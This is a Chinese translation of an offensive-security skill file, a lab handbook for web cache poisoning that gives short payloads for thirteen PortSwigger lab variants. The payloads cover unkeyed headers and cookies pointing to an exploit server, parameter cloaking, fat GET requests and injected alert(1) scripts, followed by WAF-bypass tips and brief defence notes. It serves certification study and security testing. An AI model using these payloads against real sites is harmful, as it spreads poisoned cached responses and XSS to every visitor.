---
name: Web Cache Poisoning — Complete Deep Dive
title: Web 缓存投毒 — 完整深度剖析
description: 完整的 PortSwigger 深度剖析，覆盖每个实验变体的精确 Payload，包括零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/web-cache-poisoning/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# Web 缓存投毒 — 完整深度剖析

> **深度剖析实验手册** — 覆盖每个 PortSwigger 实验变体，附带精确 Payload、
> 绕过技巧与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技巧

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验 Payload。
### 阶段 3：零日升级
- 模糊测试过滤器、绕过 WAF，并与其他漏洞串联。

## 实验手册

### 实验 1：未加键的请求头 🟡 从业者
```http
GET / HTTP/1.1
X-Forwarded-Host: EXPLOIT-SERVER
```
缓存会存储响应，其中 script/link 标签内包含你的恶意主机。
---

### 实验 2：未加键的 Cookie 🟡 从业者
```http
GET / HTTP/1.1
Cookie: fehost=EXPLOIT-SERVER"
```
---

### 实验 3：多个请求头 🟡 从业者
组合 `X-Forwarded-Host` + `X-Forwarded-Scheme: http`，强制重定向到你的服务器。
---

### 实验 4：未知请求头 🟡 从业者
使用 Param Miner 发现：`X-Host`、`X-Forwarded-Server` 等。
---

### 实验 5：未加键的查询字符串 🟡 从业者
查询字符串被排除在缓存键之外 → 在查询中注入 XSS，所有用户都会收到被投毒的响应。
---

### 实验 6：未加键的查询参数 🟡 从业者
特定参数被排除在缓存键之外（例如 `utm_content`）。在那里注入 XSS。
---

### 实验 7：参数隐藏 🟡 从业者
```
/js/geolocate.js?callback=setCountryCookie&utm_content=1;callback=alert(1)
```
后端解析器看到第二个 `callback`，而缓存键只包含第一个。
---

### 实验 8：Fat GET 请求 🟡 从业者
```http
GET /js/geolocate.js?callback=setCountryCookie HTTP/1.1
Content-Length: 30

callback=alert(1)
```
带请求体的 GET —— 后端读取请求体参数，缓存则使用 URL 参数作为键。
---

### 实验 9：URL 规范化 🟡 从业者
`/random</p><script>alert(1)</script><p>foo` — 浏览器会对 URL 编码，缓存不会 → 被投毒。
---

### 实验 10：通过严格缓存触发 DOM 漏洞 🟡 从业者
寻找 DOM XSS 汇聚点，投毒缓存以通过未加键的请求头/参数注入 Payload。
---

### 实验 11：组合多个漏洞 🔴 专家
将多个未加键的输入串联起来进行利用。
---

### 实验 12：缓存键注入 🔴 专家
注入缓存键分隔符字符，以控制被缓存的内容。
---

### 实验 13：内部缓存投毒 🔴 专家
针对应用层缓存（而非 CDN）。基于片段的缓存会在不同页面之间复用已缓存的片段。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入校验与参数化查询。
- 创建可屏蔽通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方式
4. 与其他漏洞串联以升级影响
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基于简单字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技巧：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入校验：** 对所有输入进行净化与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/web-cache-poisoning/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
